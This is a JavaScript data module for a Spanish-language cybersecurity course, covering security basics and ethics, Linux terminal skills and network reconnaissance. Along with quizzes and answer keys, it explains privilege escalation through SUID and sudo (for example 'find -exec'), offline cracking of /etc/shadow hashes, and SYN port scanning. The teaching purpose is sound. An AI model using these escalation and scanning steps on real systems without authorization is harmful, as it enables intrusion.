// Fase 8 · Ciberseguridad: de las bases a la práctica ofensiva y defensiva.
// Fundamentos y ética, Linux, reconocimiento de redes, criptografía, seguridad web,
// pruebas de penetración y defensa (SOC, respuesta a incidentes).
// Todo el contenido es propio. La práctica ofensiva se enseña solo para entornos
// propios o autorizados por escrito.
export const MODULOS_7 = [
  {
    id: "m49", fase: 8, icono: "🛡️", titulo: "Fundamentos de ciberseguridad y ética",
    resumen: "Confidencialidad, integridad y disponibilidad; amenazas, vulnerabilidades y riesgo; quién ataca y por qué; marcos como el NIST CSF; y los límites legales y éticos del hacking.",
    lab: "ctf",
    teoria: `
<p>La ciberseguridad protege la <b>información</b> y los <b>sistemas</b> que la guardan, la mueven y la procesan. No es solo un antivirus o una contraseña: es una forma de pensar que se pregunta, ante cualquier sistema, <i>qué puede salir mal, quién querría que saliera mal y qué tan grave sería</i>.</p>

<h3 class="prof">La tríada CIA: lo que estamos protegiendo</h3>
<p>Casi todo en seguridad se reduce a tres propiedades. Se conocen por sus siglas en inglés, <b>CIA</b>:</p>
<table class="t"><tr><th>Propiedad</th><th>Qué significa</th><th>Ataque que la rompe</th><th>Defensa típica</th></tr>
<tr><td><b>Confidencialidad</b></td><td>Solo quien debe puede ver los datos</td><td>Robo de una base de datos, espionaje del Wi-Fi</td><td>Cifrado, control de acceso, permisos</td></tr>
<tr><td><b>Integridad</b></td><td>Los datos no se cambian sin autorización y se nota si alguien los cambia</td><td>Cambiar el monto de una transferencia en tránsito</td><td>Hashes, firmas digitales, registros de cambios</td></tr>
<tr><td><b>Disponibilidad</b></td><td>El sistema funciona cuando se necesita</td><td>Ataque de denegación de servicio (DoS), ransomware</td><td>Redundancia, respaldos, protección anti-DDoS</td></tr></table>
<p>A la tríada se le suelen sumar dos ideas: <b>autenticidad</b> (estar seguro de quién es quién) y <b>no repudio</b> (que alguien no pueda negar que hizo algo, por ejemplo firmar un documento).</p>
<details class="pensar"><summary>🤔 Piensa: un ransomware cifra los archivos de una clínica y pide un rescate. ¿Qué propiedad de la tríada ataca primero?</summary>
<p>La <b>disponibilidad</b>: los médicos ya no pueden abrir los expedientes. Los grupos de ransomware modernos además copian los datos antes de cifrarlos y amenazan con publicarlos, así que también atacan la <b>confidencialidad</b>. Por eso se habla de «doble extorsión».</p></details>

<h3 class="prof">Vulnerabilidad, amenaza y riesgo no son lo mismo</h3>
<ul>
<li><b>Activo</b>: lo que vale y hay que proteger (datos de clientes, un servidor, la reputación).</li>
<li><b>Vulnerabilidad</b>: una debilidad (un programa sin actualizar, una contraseña «123456», un puerto abierto que nadie usa).</li>
<li><b>Amenaza</b>: algo o alguien que podría aprovechar la debilidad (un grupo criminal, un empleado molesto, un terremoto).</li>
<li><b>Exploit</b>: la técnica o el código concreto que aprovecha la vulnerabilidad.</li>
<li><b>Riesgo</b>: la combinación de qué tan probable es que pase y cuánto daño haría.</li>
</ul>
<p>Una fórmula sencilla para comparar riesgos es <b>riesgo = probabilidad × impacto</b>. No da un número exacto, pero ayuda a decidir qué arreglar primero. Ante un riesgo hay cuatro respuestas: <b>mitigarlo</b> (poner un control), <b>transferirlo</b> (un seguro, un proveedor), <b>evitarlo</b> (dejar de hacer esa actividad) o <b>aceptarlo</b> (cuando el costo de protegerse es mayor que el daño).</p>
<details class="pensar"><summary>🤔 Piensa: un servidor viejo tiene una vulnerabilidad grave, pero está apagado y desconectado en una bodega. ¿Es un riesgo alto?</summary>
<p>No por ahora. La vulnerabilidad existe, pero la probabilidad de que alguien la aproveche es casi cero porque nadie puede alcanzarlo. El riesgo cambia el día que alguien lo vuelva a conectar a la red sin actualizarlo. Por eso el inventario de equipos importa tanto como los parches.</p></details>

<h3 class="prof">Quién ataca y por qué</h3>
<table class="t"><tr><th>Actor</th><th>Motivación</th><th>Ejemplo</th></tr>
<tr><td>Cibercriminales</td><td>Dinero</td><td>Ransomware, robo de tarjetas, fraude con correos falsos</td></tr>
<tr><td>Hacktivistas</td><td>Una causa política o social</td><td>Desfigurar la web de una institución, filtrar documentos</td></tr>
<tr><td>Grupos patrocinados por Estados</td><td>Espionaje, sabotaje</td><td>Ataques persistentes y muy pacientes contra gobiernos o infraestructura (APT)</td></tr>
<tr><td>Personas internas</td><td>Venganza, dinero o descuido</td><td>Un empleado que se lleva la base de clientes, o que hace clic donde no debe</td></tr>
<tr><td>Aficionados</td><td>Curiosidad, fama</td><td>Usan herramientas hechas por otros sin entenderlas del todo</td></tr></table>
<p>La mayoría de los ataques no empieza con un genio frente a una pantalla negra. Empieza con un <b>correo de phishing</b>, una <b>contraseña reutilizada</b> o un <b>sistema sin actualizar</b>. Por eso lo básico, bien hecho, detiene la mayor parte del daño.</p>

<h3 class="prof">Defensa en profundidad y mínimo privilegio</h3>
<p>Ningún control es perfecto, así que se ponen varias capas, como las murallas, el foso y la guardia de un castillo: si una falla, la siguiente frena al atacante. Esta idea se llama <b>defensa en profundidad</b>.</p>
<ol>
<li><b>Personas</b>: capacitación contra el phishing, cultura de reportar lo raro.</li>
<li><b>Perímetro</b>: firewall, VPN, filtrado de correo.</li>
<li><b>Red</b>: segmentación con VLAN y ACL, detección de intrusos (IDS/IPS).</li>
<li><b>Equipos</b>: actualizaciones, antivirus o EDR, cifrado de disco.</li>
<li><b>Aplicaciones</b>: desarrollo seguro, validación de entradas.</li>
<li><b>Datos</b>: cifrado, respaldos fuera de línea, clasificación de la información.</li>
</ol>
<p>El <b>principio de mínimo privilegio</b> dice que cada persona y cada programa debe tener solo los permisos que necesita para su trabajo, ni uno más. Si la cuenta de la recepcionista no es administradora, un virus que entre por su correo tampoco lo será.</p>
<p>Otra idea moderna es <b>confianza cero</b> (<i>zero trust</i>): no confiar en nada solo por estar «dentro» de la red. Cada acceso se verifica: quién es, desde qué equipo, si ese equipo está sano y si de verdad necesita ese recurso.</p>
<div class="lab-box"><b>🧪 En el laboratorio:</b> abre el <i>Reto de banderas</i>. En la bandera 6 verás un fallo de mínimo privilegio: a un usuario normal le dejaron usar un programa como administrador y eso basta para leer cualquier archivo.</div>

<h3 class="prof">Marcos de trabajo: ordenar la seguridad</h3>
<p>Las organizaciones no improvisan la seguridad: siguen <b>marcos</b> que dicen qué hacer y en qué orden. El más usado como punto de partida es el <b>NIST Cybersecurity Framework (CSF) 2.0</b>, con seis funciones:</p>
<table class="t"><tr><th>Función</th><th>Pregunta que responde</th></tr>
<tr><td><b>Gobernar</b></td><td>¿Quién decide, con qué reglas y qué riesgo aceptamos?</td></tr>
<tr><td><b>Identificar</b></td><td>¿Qué tenemos y qué es lo más valioso?</td></tr>
<tr><td><b>Proteger</b></td><td>¿Cómo evitamos que pase?</td></tr>
<tr><td><b>Detectar</b></td><td>¿Cómo nos enteramos si está pasando?</td></tr>
<tr><td><b>Responder</b></td><td>¿Qué hacemos cuando pasa?</td></tr>
<tr><td><b>Recuperar</b></td><td>¿Cómo volvemos a la normalidad?</td></tr></table>
<p>Otros nombres que vas a escuchar: <b>ISO/IEC 27001</b> (norma internacional para gestionar la seguridad de la información, certificable), los <b>Controles CIS</b> (una lista priorizada de 18 controles prácticos) y <b>MITRE ATT&amp;CK</b> (un catálogo de las técnicas que usan los atacantes reales, ordenadas por etapa).</p>

<h3 class="prof">Ética y ley: la línea que no se cruza</h3>
<p>Las mismas técnicas sirven para atacar y para defender. Lo que separa a un profesional de un delincuente es el <b>permiso</b>.</p>
<ul>
<li><b>Hacker ético</b> (o de «sombrero blanco»): prueba sistemas con <b>autorización por escrito</b>, dentro de un alcance acordado, y reporta lo que encuentra para que lo arreglen.</li>
<li><b>Delincuente</b> (sombrero negro): entra sin permiso, para robar, dañar o presumir.</li>
<li>Los de <b>sombrero gris</b> entran sin permiso «para avisar». Aunque su intención sea buena, sigue siendo un acceso no autorizado y puede ser delito.</li>
</ul>
<p>Casi todos los países castigan el acceso no autorizado a sistemas, la interceptación de comunicaciones y el daño a datos. En Honduras, el Código Penal vigente desde 2020 incluye delitos informáticos. La regla práctica: <b>practica solo en tus propios equipos, en laboratorios hechos para eso (como los de esta app) o donde tengas un contrato o un programa público que lo autorice</b>. Los programas de recompensas por fallos (<i>bug bounty</i>) publican sus reglas: qué sitios se pueden probar, qué técnicas están prohibidas y cómo reportar.</p>
<details class="pensar"><summary>🤔 Piensa: encuentras por casualidad que la web de tu universidad muestra las notas de otros estudiantes si cambias un número en la dirección. ¿Qué haces?</summary>
<p>No sigas probando ni descargues nada: ya viste suficiente para saber que hay un fallo. Repórtalo de forma privada al área de TI o seguridad de la universidad, explicando cómo lo encontraste, sin publicarlo. Ese tipo de fallo se llama IDOR y lo vas a practicar, legalmente, en el laboratorio web de este curso.</p></details>

<h3 class="prof">Un mapa de la carrera</h3>
<p>La ciberseguridad tiene muchos caminos. Los más comunes al empezar:</p>
<ul>
<li><b>Analista de SOC</b> (equipo azul): vigila alertas, investiga y responde a incidentes. Es la puerta de entrada más frecuente.</li>
<li><b>Pentester</b> (equipo rojo): busca fallos con permiso y escribe reportes.</li>
<li><b>Ingeniería de seguridad de redes</b>: firewalls, VPN, segmentación. Aquí tu base de redes de este curso vale oro.</li>
<li><b>Seguridad en la nube</b>, <b>seguridad de aplicaciones</b>, <b>análisis forense</b>, <b>gobierno, riesgo y cumplimiento (GRC)</b>.</li>
</ul>
<p>Todos comparten la misma base: redes, Linux, un poco de programación y entender cómo funcionan los sistemas antes de intentar romperlos. Esta fase sigue ese orden.</p>
<div class="recuerda"><b>📌 Recuerda</b><ul><li>CIA = confidencialidad, integridad y disponibilidad.</li><li>Riesgo ≈ probabilidad × impacto; se mitiga, transfiere, evita o acepta.</li><li>Defensa en profundidad, mínimo privilegio y confianza cero.</li><li>NIST CSF 2.0: gobernar, identificar, proteger, detectar, responder y recuperar.</li><li>Sin permiso por escrito no hay hacking ético.</li></ul></div>`,
    formulas: [["Riesgo (forma cualitativa)", "riesgo = probabilidad × impacto  (p. ej. 4 × 5 = 20 en una matriz de 5 × 5)"], ["Pérdida anual esperada", "ALE = SLE × ARO  (pérdida por evento × eventos por año)"], ["Disponibilidad", "A = tiempo en servicio ÷ tiempo total  (99,9 % ≈ 8,8 h caídas al año)"]],
    ejemplo: `<p><b>Priorizar tres riesgos en una pequeña empresa con una matriz de 5 × 5.</b></p>
<table class="t"><tr><th>Riesgo</th><th>Probabilidad</th><th>Impacto</th><th>Puntaje</th></tr>
<tr><td>Phishing roba la contraseña del correo de contabilidad</td><td>4</td><td>4</td><td><b>16</b></td></tr>
<tr><td>Ransomware cifra el servidor de archivos sin respaldo</td><td>3</td><td>5</td><td><b>15</b></td></tr>
<tr><td>Robo físico de una laptop sin cifrar</td><td>2</td><td>3</td><td><b>6</b></td></tr></table>
<p>Primero: activar la verificación en dos pasos en el correo y capacitar contra el phishing (costo bajo, baja mucho la probabilidad). Segundo: respaldos diarios fuera de línea (baja el impacto del ransomware de 5 a 2). Tercero: cifrar el disco de las laptops.</p>
<p>Con la fórmula ALE: si un incidente de ransomware cuesta L 400 000 (SLE) y se espera uno cada 4 años (ARO = 0,25), la pérdida anual esperada es L 100 000. Un sistema de respaldos de L 30 000 al año se justifica.</p>`,
    error: "Creer que la seguridad es un producto que se compra una vez (un firewall, un antivirus) y no un proceso continuo de identificar, proteger, detectar, responder y recuperar.",
    quiz: [
      { q: "Un atacante cambia el monto de una transferencia mientras viaja por la red. ¿Qué propiedad de la tríada CIA viola?", o: ["Integridad", "Confidencialidad", "Disponibilidad", "No repudio"], a: 0, d: 1, e: "Los datos llegaron cambiados sin autorización." },
      { q: "¿Qué es una vulnerabilidad?", o: ["Una debilidad que podría aprovecharse", "Un atacante con motivos", "El código que aprovecha un fallo", "El daño causado por un incidente"], a: 0, d: 1, e: "La amenaza es quien ataca y el exploit es la técnica concreta." },
      { q: "¿Qué dice el principio de mínimo privilegio?", o: ["Cada usuario y programa debe tener solo los permisos que necesita", "Los administradores deben tener todos los permisos", "Hay que usar la menor cantidad de contraseñas posible", "El firewall debe bloquear todo el tráfico"], a: 0, d: 1, e: "Así, si una cuenta cae, el daño queda limitado." },
      { q: "¿Qué distingue al hacking ético de un delito?", o: ["La autorización por escrito y un alcance acordado", "Usar herramientas gratuitas", "Avisar después de entrar", "No borrar nada"], a: 0, d: 1, e: "Entrar sin permiso «para avisar» sigue siendo acceso no autorizado." },
      { q: "Contratar un seguro contra ciberataques es una forma de…", o: ["Transferir el riesgo", "Mitigar el riesgo", "Evitar el riesgo", "Aceptar el riesgo"], a: 0, d: 2, e: "El daño económico pasa a otro, aunque el incidente puede ocurrir igual." },
      { q: "¿Qué función del NIST CSF 2.0 se añadió para cubrir quién decide y qué riesgo se acepta?", o: ["Gobernar", "Identificar", "Detectar", "Recuperar"], a: 0, d: 2, e: "La versión 2.0 (2024) sumó Gobernar a las cinco funciones originales." },
      { q: "¿Qué es MITRE ATT&CK?", o: ["Un catálogo de técnicas reales de los atacantes ordenadas por etapa", "Un antivirus gratuito", "Una norma certificable de gestión de seguridad", "Un tipo de firewall"], a: 0, d: 3, e: "Lo usan los equipos de defensa para saber qué detectar y los de ataque para simular amenazas reales." },
      { q: "Un evento cuesta L 200 000 y se espera una vez cada 5 años. ¿Cuál es la pérdida anual esperada (ALE)?", o: ["L 40 000", "L 1 000 000", "L 200 000", "L 20 000"], a: 0, d: 3, e: "ALE = SLE × ARO = 200 000 × 0,2." },
      { q: "En «confianza cero», ¿qué cambia respecto al modelo tradicional?", o: ["Estar dentro de la red no da confianza: cada acceso se verifica", "Se elimina el firewall perimetral", "Nadie usa contraseñas", "Solo se confía en los equipos de la oficina"], a: 0, d: 4, e: "Se verifica identidad, estado del equipo y necesidad en cada acceso." },
    ],
  },

  {
    id: "m50", fase: 8, icono: "🐧", titulo: "Linux y la terminal para seguridad",
    resumen: "Moverse por el sistema de archivos, leer y buscar con cat, grep y find, entender usuarios, grupos y permisos (rwx, SUID), procesos, servicios y los primeros scripts en bash.",
    lab: "ctf",
    teoria: `
<p>Casi todos los servidores de Internet, los equipos de red y las herramientas de seguridad corren sobre <b>Linux</b>. Saber usar la terminal no es opcional en ciberseguridad: es como saber leer. La buena noticia es que con unos 25 comandos se hace el 90 % del trabajo diario.</p>

<h3 class="prof">El sistema de archivos: todo cuelga de /</h3>
<p>En Linux no hay «C:» ni «D:». Todo empieza en la raíz <code>/</code> y de ahí cuelgan carpetas con funciones fijas:</p>
<table class="t"><tr><th>Carpeta</th><th>Qué guarda</th><th>Por qué le interesa a seguridad</th></tr>
<tr><td><code>/home</code></td><td>Las carpetas de cada usuario</td><td>Archivos personales, historiales, llaves SSH</td></tr>
<tr><td><code>/root</code></td><td>La carpeta del administrador</td><td>El premio de una escalada de privilegios</td></tr>
<tr><td><code>/etc</code></td><td>Configuración del sistema</td><td><code>/etc/passwd</code>, <code>/etc/shadow</code>, <code>/etc/sudoers</code></td></tr>
<tr><td><code>/var/log</code></td><td>Registros (logs)</td><td>Quién entró, qué falló, rastros de ataques</td></tr>
<tr><td><code>/tmp</code></td><td>Temporales, cualquiera escribe</td><td>Lugar típico donde un atacante deja sus herramientas</td></tr>
<tr><td><code>/usr/bin</code>, <code>/bin</code></td><td>Programas</td><td>Binarios con permisos especiales (SUID)</td></tr></table>
<p>Una ruta que empieza con <code>/</code> es <b>absoluta</b> (<code>/var/log/auth.log</code>). Una que no, es <b>relativa</b> a donde estás (<code>log/auth.log</code>). <code>.</code> es la carpeta actual, <code>..</code> la de arriba y <code>~</code> tu carpeta personal.</p>

<h3 class="prof">Los comandos que vas a usar todos los días</h3>
<table class="t"><tr><th>Comando</th><th>Para qué</th><th>Ejemplo</th></tr>
<tr><td><code>pwd</code></td><td>¿Dónde estoy?</td><td><code>pwd</code></td></tr>
<tr><td><code>ls -la</code></td><td>Listar todo, incluidos los ocultos, con permisos</td><td><code>ls -la /etc</code></td></tr>
<tr><td><code>cd</code></td><td>Cambiar de carpeta</td><td><code>cd /var/log</code></td></tr>
<tr><td><code>cat</code>, <code>head</code>, <code>tail</code></td><td>Ver un archivo, su principio o su final</td><td><code>tail -n 20 auth.log</code></td></tr>
<tr><td><code>grep</code></td><td>Buscar texto dentro de archivos</td><td><code>grep -i "failed" auth.log</code></td></tr>
<tr><td><code>find</code></td><td>Buscar archivos por nombre, dueño o permisos</td><td><code>find / -name "*.bak" 2&gt;/dev/null</code></td></tr>
<tr><td><code>wc -l</code></td><td>Contar líneas</td><td><code>wc -l auth.log</code></td></tr>
<tr><td><code>whoami</code>, <code>id</code></td><td>¿Quién soy y en qué grupos estoy?</td><td><code>id</code></td></tr>
<tr><td><code>sudo -l</code></td><td>¿Qué puedo ejecutar como administrador?</td><td><code>sudo -l</code></td></tr>
<tr><td><code>ps aux</code>, <code>ss -tulpn</code></td><td>Procesos y puertos abiertos</td><td><code>ss -tulpn</code></td></tr></table>
<p>Los archivos que empiezan con punto (<code>.bashrc</code>, <code>.ssh</code>) están <b>ocultos</b>: <code>ls</code> no los muestra, <code>ls -a</code> sí. Un nombre con espacios se escribe entre comillas (<code>cat "mis notas.txt"</code>) o escapando cada espacio con una barra (<code>cat mis\ notas.txt</code>).</p>
<div class="lab-box"><b>🧪 En el laboratorio:</b> las banderas 1 a 4 del <i>Reto de banderas</i> se resuelven solo con estos comandos: archivos ocultos, nombres con espacios, <code>find</code> por extensión y <code>grep</code> dentro de un registro de 400 líneas.</div>

<h3 class="prof">Tuberías y redirecciones: combinar comandos</h3>
<p>El poder de la terminal está en unir comandos pequeños. La <b>tubería</b> <code>|</code> pasa la salida de uno a la entrada del siguiente:</p>
<pre>grep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -nr | head</pre>
<p>Esa línea responde «¿desde qué IP intentaron entrar más veces con una contraseña equivocada?»: busca los intentos fallidos, saca la columna de la IP, las ordena, las cuenta y muestra las diez que más se repiten. Es análisis forense en una línea.</p>
<p>Las <b>redirecciones</b> mandan la salida a un archivo: <code>&gt;</code> lo sobrescribe, <code>&gt;&gt;</code> agrega al final y <code>2&gt;/dev/null</code> tira los mensajes de error (muy útil con <code>find</code>, que se queja de cada carpeta que no puede abrir).</p>
<details class="pensar"><summary>🤔 Piensa: ¿qué hace <code>cat /etc/passwd | grep bash | wc -l</code>?</summary>
<p>Cuenta cuántos usuarios tienen <code>bash</code> como intérprete, es decir, cuántas cuentas pueden abrir una terminal. Las cuentas de servicio suelen tener <code>/usr/sbin/nologin</code> y no aparecen en ese conteo.</p></details>

<h3 class="prof">Usuarios, grupos y el archivo /etc/passwd</h3>
<p>Cada usuario tiene un número (<b>UID</b>). El administrador, <b>root</b>, es siempre el UID 0 y puede hacer cualquier cosa. Cada línea de <code>/etc/passwd</code> describe una cuenta:</p>
<pre>estudiante:x:1000:1000:Estudiante:/home/estudiante:/bin/bash
 usuario  │  UID  GID  descripción   carpeta personal   intérprete
          └ la «x» dice que el hash de la contraseña está en /etc/shadow</pre>
<p><code>/etc/passwd</code> lo puede leer cualquiera; por eso las contraseñas se movieron a <code>/etc/shadow</code>, que solo lee root. Si un atacante consigue leer <code>shadow</code>, puede intentar descifrar los hashes sin conexión.</p>

<h3 class="prof">Permisos: rwx y los tres públicos</h3>
<p>Cada archivo tiene un <b>dueño</b>, un <b>grupo</b> y permisos para tres públicos: el dueño, el grupo y «todos los demás». Así se leen en <code>ls -l</code>:</p>
<pre>-rwxr-x---  1 ana  ventas  2048  informe.sh
│└┬┘└┬┘└┬┘
│ │  │  └── otros: ---  (nada)
│ │  └───── grupo ventas: r-x  (leer y ejecutar)
│ └──────── dueña ana: rwx  (leer, escribir y ejecutar)
└────────── tipo: - archivo, d carpeta, l enlace</pre>
<p>En números (octal) cada letra vale: <b>r = 4</b>, <b>w = 2</b>, <b>x = 1</b>. Se suman por público: <code>rwx r-x ---</code> = 7 5 0, así que <code>chmod 750 informe.sh</code>. En una carpeta, <code>x</code> significa poder entrar en ella.</p>
<table class="t"><tr><th>Octal</th><th>Letras</th><th>Uso típico</th></tr>
<tr><td>644</td><td>rw-r--r--</td><td>Archivos normales</td></tr>
<tr><td>600</td><td>rw-------</td><td>Llaves privadas SSH, secretos</td></tr>
<tr><td>755</td><td>rwxr-xr-x</td><td>Programas y carpetas</td></tr>
<tr><td>777</td><td>rwxrwxrwx</td><td>Casi siempre un error de seguridad</td></tr></table>
<details class="pensar"><summary>🤔 Piensa: tu llave privada <code>~/.ssh/id_ed25519</code> tiene permisos 644. ¿Qué problema hay?</summary>
<p>Cualquier usuario del sistema puede leerla y suplantarte en todos los servidores donde esa llave te da acceso. Debe ser 600 (solo tú). De hecho, SSH se niega a usar una llave privada con permisos tan abiertos.</p></details>

<h3 class="prof">SUID y sudo: poder prestado</h3>
<p>A veces un usuario normal necesita hacer algo de administrador, por ejemplo cambiar su propia contraseña (lo que exige escribir en <code>/etc/shadow</code>). Linux lo resuelve con dos mecanismos:</p>
<ul>
<li><b>SUID</b>: un programa con este permiso corre con los permisos de su <b>dueño</b>, no de quien lo ejecuta. Se ve como una <code>s</code> en lugar de la <code>x</code>: <code>-rwsr-xr-x root /usr/bin/passwd</code>. Se buscan así: <code>find / -perm -4000 2&gt;/dev/null</code>.</li>
<li><b>sudo</b>: permite ejecutar comandos concretos como root si <code>/etc/sudoers</code> lo autoriza. <code>sudo -l</code> muestra qué te dejaron.</li>
</ul>
<p>Ambos son normales y necesarios, pero son la causa número uno de <b>escaladas de privilegios</b>: si un programa con SUID de root, o permitido con sudo, deja leer archivos o abrir una terminal, el usuario normal se convierte en root. Programas inocentes como <code>find</code>, <code>vim</code>, <code>less</code> o <code>python</code> tienen opciones para ejecutar otros comandos, así que nunca deberían darse con sudo a un usuario común.</p>
<div class="lab-box"><b>🧪 En el laboratorio:</b> las banderas 6 y 7 son exactamente esto. Revisa <code>sudo -l</code>, mira qué opción de <code>find</code> ejecuta comandos y luego busca un programa raro con SUID en <code>/usr/local/bin</code>.</div>

<h3 class="prof">Procesos, servicios y red desde la terminal</h3>
<ul>
<li><code>ps aux</code> lista todos los procesos con su usuario. Un proceso de root que no reconoces es una alarma.</li>
<li><code>ss -tulpn</code> muestra qué puertos están escuchando y qué programa los abrió. Un puerto inesperado puede ser una puerta trasera.</li>
<li><code>systemctl status ssh</code> dice si un servicio está activo; <code>systemctl disable</code> lo quita del arranque.</li>
<li><code>ip a</code> muestra las interfaces y sus IP; <code>ip route</code>, la tabla de rutas. Es el mismo conocimiento de las fases de redes, ahora desde Linux.</li>
</ul>

<h3 class="prof">Codificar no es cifrar</h3>
<p><b>Base64</b> convierte cualquier dato en letras y números para que viaje por sistemas que solo aceptan texto (correos, URLs, JSON). <b>No protege nada</b>: cualquiera lo revierte con <code>base64 -d</code>. Si ves en un archivo de configuración algo como <code>cGFzc3dvcmQ=</code>, no está «encriptado», está a la vista. Lo mismo pasa con el hexadecimal y con la codificación de URL (<code>%20</code>).</p>

<h3 class="prof">Tu primer script en bash</h3>
<p>Lo que repites, se automatiza. Un script es un archivo de texto con comandos:</p>
<pre>#!/bin/bash
# vigila.sh: avisa si hay más de 20 intentos fallidos desde una IP
grep "Failed password" /var/log/auth.log \\
  | awk '{print $11}' | sort | uniq -c \\
  | while read n ip; do
      if [ "$n" -gt 20 ]; then echo "ALERTA: $ip falló $n veces"; fi
    done</pre>
<p>Se le da permiso de ejecución con <code>chmod +x vigila.sh</code> y se corre con <code>./vigila.sh</code>. La primera línea, <code>#!/bin/bash</code>, dice qué intérprete lo ejecuta.</p>
<div class="recuerda"><b>📌 Recuerda</b><ul><li><code>ls -la</code> muestra ocultos y permisos; <code>find</code> busca archivos y <code>grep</code> busca dentro de ellos.</li><li>r = 4, w = 2, x = 1; 600 para secretos, 777 casi nunca.</li><li>SUID corre con los permisos del dueño; <code>sudo -l</code> dice qué puedes hacer como root.</li><li>Base64 es una codificación, no un cifrado.</li><li>Las tuberías <code>|</code> convierten comandos simples en análisis potentes.</li></ul></div>`,
    formulas: [["Permisos en octal", "r = 4 · w = 2 · x = 1 → rwxr-x--- = 750"], ["Bit SUID", "permiso 4000 (s en el lugar de la x del dueño) · buscar: find / -perm -4000"], ["Tamaño de Base64", "salida ≈ 4/3 × entrada (cada 3 bytes → 4 caracteres)"]],
    ejemplo: `<p><b>Encontrar en un registro la IP que más intentos fallidos hizo por SSH.</b></p>
<pre>$ grep "Failed password" /var/log/auth.log | wc -l
1874
$ grep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -nr | head -3
   1702 203.0.113.45
    121 10.0.5.77
     51 10.0.5.23</pre>
<p>Una sola IP externa hizo 1702 de los 1874 intentos: es un ataque de fuerza bruta. Defensas: bloquearla en el firewall, desactivar el inicio de sesión con contraseña en SSH (usar solo llaves) y poner una herramienta que bloquee IP tras varios fallos.</p>`,
    error: "Arreglar un problema de permisos con chmod 777: el programa funciona, pero cualquier usuario (o malware) puede modificar el archivo.",
    quiz: [
      { q: "¿Qué comando muestra también los archivos ocultos?", o: ["ls -a", "ls -h", "cat -a", "pwd -a"], a: 0, d: 1, e: "Los archivos ocultos empiezan con un punto." },
      { q: "¿Qué hace grep?", o: ["Busca texto dentro de archivos", "Busca archivos por nombre", "Cambia permisos", "Muestra los procesos"], a: 0, d: 1, e: "Para buscar archivos por nombre se usa find." },
      { q: "¿Qué UID tiene siempre root?", o: ["0", "1", "1000", "65535"], a: 0, d: 1, e: "Cualquier cuenta con UID 0 tiene poderes de administrador." },
      { q: "¿Qué permisos representa 640?", o: ["rw-r-----", "rwxr-----", "rw-rw----", "r--r-----"], a: 0, d: 2, e: "6 = 4 + 2 (rw), 4 = r, 0 = nada." },
      { q: "¿En qué archivo se guardan los hashes de las contraseñas de Linux?", o: ["/etc/shadow", "/etc/passwd", "/etc/hosts", "/var/log/auth.log"], a: 0, d: 2, e: "/etc/passwd es legible por todos; por eso los hashes se movieron a shadow." },
      { q: "Ves «cGFzc3dvcmQ=» en un archivo de configuración. ¿Qué es lo más probable?", o: ["Texto en Base64, que cualquiera puede decodificar", "Un hash imposible de revertir", "Un texto cifrado con AES", "Una dirección IPv6"], a: 0, d: 2, e: "El signo = al final es típico de Base64." },
      { q: "¿Qué comando lista los programas con el bit SUID?", o: ["find / -perm -4000 2>/dev/null", "ls -suid /", "grep SUID /etc/passwd", "sudo -l"], a: 0, d: 3, e: "sudo -l lista otra cosa: lo que tu usuario puede correr como root." },
      { q: "¿Por qué es peligroso permitir «sudo find» a un usuario común?", o: ["find puede ejecutar otros comandos con -exec, que correrían como root", "find borra archivos al buscar", "find envía datos por la red", "No es peligroso"], a: 0, d: 3, e: "Con -exec se lee cualquier archivo o se abre una terminal de root." },
      { q: "¿Qué hace 2>/dev/null al final de un comando?", o: ["Descarta los mensajes de error", "Guarda la salida en un archivo", "Ejecuta el comando dos veces", "Lo corre como root"], a: 0, d: 4, e: "El 2 es la salida de errores; /dev/null es un «agujero negro»." },
    ],
  },

  {
    id: "m51", fase: 8, icono: "🔭", titulo: "Redes desde la mirada del atacante y del defensor",
    resumen: "Reconocimiento pasivo y activo, escaneo de puertos y servicios, captura y análisis de tráfico, protocolos inseguros y cómo se ven los ataques de red desde el lado de la defensa.",
    lab: "switch",
    teoria: `
<p>Todo lo que aprendiste de redes en las fases anteriores es la base de la ciberseguridad. Un atacante necesita entender TCP, IP, DNS y las VLAN para moverse; un defensor necesita lo mismo para verlo venir. Este tema mira la red con los dos sombreros.</p>

<h3 class="prof">Las fases de un ataque</h3>
<p>Los ataques serios siguen un orden parecido, que los defensores llaman la <b>cadena de ataque</b> (<i>kill chain</i>):</p>
<ol>
<li><b>Reconocimiento</b>: averiguar todo lo posible del objetivo.</li>
<li><b>Escaneo y enumeración</b>: descubrir equipos, puertos, servicios y versiones.</li>
<li><b>Acceso inicial</b>: phishing, contraseña filtrada o un servicio vulnerable.</li>
<li><b>Escalada de privilegios</b>: pasar de usuario común a administrador.</li>
<li><b>Movimiento lateral</b>: saltar a otros equipos de la red.</li>
<li><b>Persistencia</b>: quedarse aunque reinicien o cambien contraseñas.</li>
<li><b>Objetivo</b>: robar datos, cifrarlos o sabotear.</li>
</ol>
<p>Cada fase deja huellas. El defensor que corta la cadena en el paso 2 se ahorra los otros cinco.</p>

<h3 class="prof">Reconocimiento pasivo: mirar sin tocar</h3>
<p>Se llama <b>OSINT</b> (inteligencia de fuentes abiertas) a reunir información pública sin enviar ni un paquete al objetivo:</p>
<ul>
<li>Registros <b>DNS</b> públicos: subdominios, servidores de correo (MX), proveedores.</li>
<li>Registros de dominio y bloques de IP asignados.</li>
<li>Certificados TLS publicados en los registros de transparencia, que delatan nombres de servidores internos.</li>
<li>Redes sociales y ofertas de trabajo: «buscamos experto en tal firewall» revela qué equipo usan.</li>
<li>Buscadores de dispositivos conectados a Internet, que muestran qué puertos tiene abiertos una IP.</li>
</ul>
<p>Como defensor, haz este ejercicio con tu propia organización: lo que tú encuentres, lo encuentra cualquiera.</p>

<h3 class="prof">Escaneo de puertos: tocar la puerta</h3>
<p>Recuerda el saludo de tres pasos de TCP: <code>SYN → SYN-ACK → ACK</code>. Un escáner de puertos aprovecha cómo responde un equipo:</p>
<table class="t"><tr><th>Respuesta a un SYN</th><th>Estado del puerto</th><th>Qué significa</th></tr>
<tr><td>SYN-ACK</td><td><b>Abierto</b></td><td>Hay un servicio escuchando</td></tr>
<tr><td>RST</td><td><b>Cerrado</b></td><td>El equipo existe pero nada escucha ahí</td></tr>
<tr><td>Nada (o ICMP inalcanzable)</td><td><b>Filtrado</b></td><td>Un firewall se traga el paquete</td></tr></table>
<p>El escaneo <b>SYN</b> («medio abierto») manda el SYN, recibe el SYN-ACK y corta con un RST sin completar la conexión: es rápido y deja menos rastro en las aplicaciones. Para UDP no hay saludo, así que un puerto que no responde puede estar abierto o filtrado, y por eso escanear UDP es lento y ambiguo.</p>
